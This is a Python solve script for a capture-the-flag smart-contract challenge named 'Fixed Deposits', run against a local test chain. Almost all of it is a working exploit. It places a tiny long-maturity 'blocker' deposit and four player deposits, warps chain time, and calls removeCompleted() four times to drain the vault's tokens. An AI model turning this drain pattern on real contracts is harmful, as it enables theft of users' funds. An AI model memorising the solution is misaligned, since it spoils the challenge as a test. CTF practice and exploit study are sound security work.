#!/usr/bin/env python3
"""
Fixed Deposits CTF - Solve Script
Usage:
    python solve.py
    python solve.py <rpc_url> <private_key> <challenge_address>

Assumptions:
    - The RPC supports time travel via one of:
      `evm_increaseTime`, `evm_setNextBlockTimestamp`, or `anvil_setBlockTimestampInterval`.
    - The player private key controls the funded player account.
"""

import os
import sys
from web3 import Web3


DEFAULT_RPC_URL = "http://localhost:8545"
DEFAULT_CHALLENGE_ADDR = "0xB7b5C0370f3f3A6F879F112c854bfA858B7d8c2E"
PRIVATE_KEY_ENV_VAR = "CTF_PLAYER_PRIVATE_KEY"
RPC_URL_ENV_VAR = "CTF_RPC_URL"

if len(sys.argv) == 1 and os.environ.get(PRIVATE_KEY_ENV_VAR):
    RPC_URL, PRIVATE_KEY, CHALLENGE_ADDR = (
        os.environ.get(RPC_URL_ENV_VAR, DEFAULT_RPC_URL),
        os.environ[PRIVATE_KEY_ENV_VAR],
        DEFAULT_CHALLENGE_ADDR,
    )
elif len(sys.argv) == 4:
    RPC_URL, PRIVATE_KEY, CHALLENGE_ADDR = sys.argv[1], sys.argv[2], sys.argv[3]
else:
    print(
        f"{__doc__}\nEnvironment:\n"
        f"    {PRIVATE_KEY_ENV_VAR}=0x...  # required when private_key is omitted\n"
        f"    {RPC_URL_ENV_VAR}=http://... # optional override for the default RPC placeholder"
    )
    sys.exit(1)

w3 = Web3(Web3.HTTPProvider(RPC_URL))
assert w3.is_connected(), "Cannot connect to RPC"

account = w3.eth.account.from_key(PRIVATE_KEY)
PLAYER = account.address


CHALLENGE_ABI = [
    {
        "name": "token",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "vault",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "deposit",
        "type": "function",
        "stateMutability": "nonpayable",
        "inputs": [
            {"name": "owner", "type": "address"},
            {"name": "amount", "type": "uint256"},
            {"name": "maturity", "type": "uint256"},
        ],
        "outputs": [],
    },
    {
        "name": "removeCompleted",
        "type": "function",
        "stateMutability": "nonpayable",
        "inputs": [],
        "outputs": [],
    },
    {
        "name": "withdrawAll",
        "type": "function",
        "stateMutability": "nonpayable",
        "inputs": [],
        "outputs": [],
    },
    {
        "name": "isSolved",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "bool"}],
    },
    {
        "name": "vaultInitialBalance",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "uint256"}],
    },
    {
        "name": "settlementCount",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "uint8"}],
    },
]

ERC20_ABI = [
    {
        "name": "approve",
        "type": "function",
        "stateMutability": "nonpayable",
        "inputs": [
            {"name": "spender", "type": "address"},
            {"name": "amount", "type": "uint256"},
        ],
        "outputs": [{"type": "bool"}],
    },
    {
        "name": "balanceOf",
        "type": "function",
        "stateMutability": "view",
        "inputs": [{"name": "account", "type": "address"}],
        "outputs": [{"type": "uint256"}],
    },
    {
        "name": "allowance",
        "type": "function",
        "stateMutability": "view",
        "inputs": [
            {"name": "owner", "type": "address"},
            {"name": "spender", "type": "address"},
        ],
        "outputs": [{"type": "uint256"}],
    },
]


def send(fn, value=0):
    tx = fn.build_transaction(
        {
            "from": account.address,
            "nonce": w3.eth.get_transaction_count(account.address),
            "gas": 3_000_000,
            "gasPrice": w3.eth.gas_price,
            "value": value,
        }
    )
    signed = account.sign_transaction(tx)
    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    ok = receipt.status == 1
    print(f"    tx {tx_hash.hex()[:18]}… {'OK' if ok else 'REVERTED'}")
    if not ok:
        raise RuntimeError(f"transaction reverted: {tx_hash.hex()}")
    return receipt


def rpc_try(method, params):
    response = w3.provider.make_request(method, params)
    if "error" in response:
        return False, response["error"]
    return True, response.get("result")


def mine():
    for method, params in (
        ("evm_mine", []),
        ("anvil_mine", [1]),
        ("hardhat_mine", ["0x1"]),
    ):
        ok, _ = rpc_try(method, params)
        if ok:
            return
    raise RuntimeError("failed to mine block with known RPC methods")


def warp_to(timestamp):
    latest = w3.eth.get_block("latest").timestamp
    delta = timestamp - latest
    if delta <= 0:
        mine()
        return

    attempts = [
        ("evm_setNextBlockTimestamp", [timestamp]),
        ("anvil_setNextBlockTimestamp", [timestamp]),
        ("hardhat_setNextBlockTimestamp", [timestamp]),
        ("evm_increaseTime", [delta]),
        ("anvil_increaseTime", [delta]),
        ("hardhat_increaseTime", [delta]),
        ("anvil_setBlockTimestampInterval", [delta]),
    ]
    errors = []

    for method, params in attempts:
        ok, result = rpc_try(method, params)
        if ok:
            mine()
            if method == "anvil_setBlockTimestampInterval":
                rpc_try("anvil_setBlockTimestampInterval", [1])
            return
        errors.append(f"{method}: {result}")

    raise RuntimeError(
        "RPC does not support a known time-warp method. Tried:\n  "
        + "\n  ".join(errors)
    )


def check_warp_support():
    latest = w3.eth.get_block("latest").timestamp
    probe_target = latest + 2
    try:
        warp_to(probe_target)
        observed = w3.eth.get_block("latest").timestamp
        if observed < probe_target:
            raise RuntimeError(
                f"timestamp probe failed: expected >= {probe_target}, got {observed}"
            )
    except Exception as exc:
        raise RuntimeError(
            "time-warp support is required for this exploit path, but the RPC rejected it"
        ) from exc


def fmt(amount):
    return f"{amount / 10**18:,.6f}"


def main():
    challenge = w3.eth.contract(
        address=w3.to_checksum_address(CHALLENGE_ADDR), abi=CHALLENGE_ABI
    )
    token_addr = challenge.functions.token().call()
    vault_addr = challenge.functions.vault().call()
    token = w3.eth.contract(address=token_addr, abi=ERC20_ABI)

    player_balance = token.functions.balanceOf(PLAYER).call()
    vault_balance_before = token.functions.balanceOf(vault_addr).call()
    initial_vault_balance = challenge.functions.vaultInitialBalance().call()

    print(f"[*] Chain ID           : {w3.eth.chain_id}")
    print(f"[*] Player             : {PLAYER}")
    print(f"[*] Challenge          : {challenge.address}")
    print(f"[*] Token              : {token_addr}")
    print(f"[*] Vault              : {vault_addr}")
    print(f"[*] Player token bal   : {fmt(player_balance)}")
    print(f"[*] Vault token bal    : {fmt(vault_balance_before)}")
    print(f"[*] Vault initial bal  : {fmt(initial_vault_balance)}")

    if player_balance <= 4:
        print("[*] Player balance is low, attempting recovery with withdrawAll()")
        send(challenge.functions.withdrawAll())
        player_balance = token.functions.balanceOf(PLAYER).call()
        vault_balance_before = token.functions.balanceOf(vault_addr).call()
        print(f"[*] Recovered player bal: {fmt(player_balance)}")
        print(f"[*] Current vault bal   : {fmt(vault_balance_before)}")

    assert player_balance > 4, "player balance too small after withdrawAll recovery"

    allowance = token.functions.allowance(PLAYER, vault_addr).call()
    if allowance < player_balance:
        print("[*] Approving vault to pull player tokens")
        send(token.functions.approve(vault_addr, 2**256 - 1))

    latest = w3.eth.get_block("latest").timestamp
    print("[*] Probing timestamp control support")
    check_warp_support()
    latest = w3.eth.get_block("latest").timestamp

    blocker_owner = "0x0000000000000000000000000000000000000000"
    blocker_amount = 1
    blocker_maturity = latest + 400 * 365 * 24 * 60 * 60

    attack_total = player_balance - blocker_amount
    split = attack_total // 4
    deposits = [split, split, split, attack_total - (3 * split)]
    attack_maturity = latest + 100 * 365 * 24 * 60 * 60

    print("[*] Creating blocker deposit")
    send(challenge.functions.deposit(blocker_owner, blocker_amount, blocker_maturity))

    print("[*] Creating 4 player deposits")
    for i, amount in enumerate(deposits, start=1):
        print(f"    deposit {i}: {fmt(amount)} tokens")
        send(challenge.functions.deposit(PLAYER, amount, attack_maturity))

    print("[*] Warping past player maturity")
    warp_to(attack_maturity + 1)

    print("[*] Calling removeCompleted() 4 times")
    for i in range(4):
        print(f"    settlement {i + 1}")
        send(challenge.functions.removeCompleted())
        current_vault_balance = token.functions.balanceOf(vault_addr).call()
        current_player_balance = token.functions.balanceOf(PLAYER).call()
        settlements = challenge.functions.settlementCount().call()
        print(
            f"      vault={fmt(current_vault_balance)} "
            f"player={fmt(current_player_balance)} "
            f"settlements={settlements}"
        )

    solved = challenge.functions.isSolved().call()
    vault_balance_after = token.functions.balanceOf(vault_addr).call()
    player_balance_after = token.functions.balanceOf(PLAYER).call()

    print(f"[*] Final player token bal: {fmt(player_balance_after)}")
    print(f"[*] Final vault token bal : {fmt(vault_balance_after)}")
    print(f"[*] Solved                : {solved}")

    if not solved:
        raise SystemExit("exploit did not solve the challenge")


if __name__ == "__main__":
    main()
